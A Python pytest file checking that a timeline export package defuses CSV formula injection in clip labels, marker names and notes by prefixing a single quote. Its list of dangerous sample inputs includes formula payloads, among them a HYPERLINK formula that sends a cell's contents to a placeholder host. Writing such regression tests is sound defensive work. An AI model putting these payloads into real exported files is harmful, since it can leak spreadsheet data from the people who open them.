"""w34-sec item 4 (scan finding 19): the package CSVs never start a text cell with a formula character.

<name>-clips.csv and <name>-markers.csv copied clip labels, marker names and notes verbatim, so a label "=1+1" (or
=HYPERLINK(...)) was evaluated as a formula when the artist opened the CSV in Excel or LibreOffice. Every text cell that
starts with = + - @ TAB or CR is now prefixed with a single quote (OWASP CSV injection); numbers, frames and timecodes
are unchanged.
"""
from __future__ import annotations

import csv
import io
from fractions import Fraction
from types import SimpleNamespace

import pytest

from tests.backend.fixtures.timeline_export import support

DANGEROUS = ["=1+1", "+SUM(A1)", "-2+3", "@cmd", "\tTabbed", "\rCarriage", '=HYPERLINK("http://x/?"&A2,"open")']


@pytest.fixture(scope="module")
def package():
    support.load_package()
    return support.submodule("export_package")


def _rows(text: str) -> list[list[str]]:
    return list(csv.reader(io.StringIO(text.lstrip("\ufeff"))))


def _plan(labels, markers):
    clips = [SimpleNamespace(id=f"c{i}", track="V1", kind="gap", record_start=i * 10, record_end=i * 10 + 10, duration=10,
                             enabled=True, info=None, label=label) for i, label in enumerate(labels)]
    marks = [SimpleNamespace(id=f"m{i}", frame=i, duration=0, name=name, note=note) for i, (name, note) in enumerate(markers)]
    return SimpleNamespace(storyline=clips, overlays=[], markers=marks, rate=Fraction(24), start_tc_frame=86400, drop_frame=False)


def test_a_clip_label_that_starts_a_formula_is_written_as_text(package):
    rows = _rows(package.clips_csv(_plan(DANGEROUS, []), {}))
    labels = [row[-1] for row in rows[1:]]
    assert labels == ["'" + value for value in DANGEROUS], labels


def test_marker_names_and_notes_that_start_a_formula_are_written_as_text(package):
    rows = _rows(package.markers_csv(_plan([], [(value, value) for value in DANGEROUS])))
    assert [row[5] for row in rows[1:]] == ["'" + value for value in DANGEROUS]
    assert [row[6] for row in rows[1:]] == ["'" + value for value in DANGEROUS]


def test_numbers_timecodes_and_plain_text_are_unchanged(package):
    rows = _rows(package.clips_csv(_plan(["Harbour at dusk", "A-roll"], []), {}))
    assert [row[-1] for row in rows[1:]] == ["Harbour at dusk", "A-roll"]
    assert rows[1][3:8] == ["0", "10", "01:00:00:00", "01:00:00:10", "10"]
    marks = _rows(package.markers_csv(_plan([], [("B in", ""), ("Gate", "a note")])))
    assert marks[1] == ["m0", "0", "01:00:00:00", "0.000", "0", "B in", ""]
    assert marks[2][1:4] == ["1", "01:00:00:01", "0.042"]
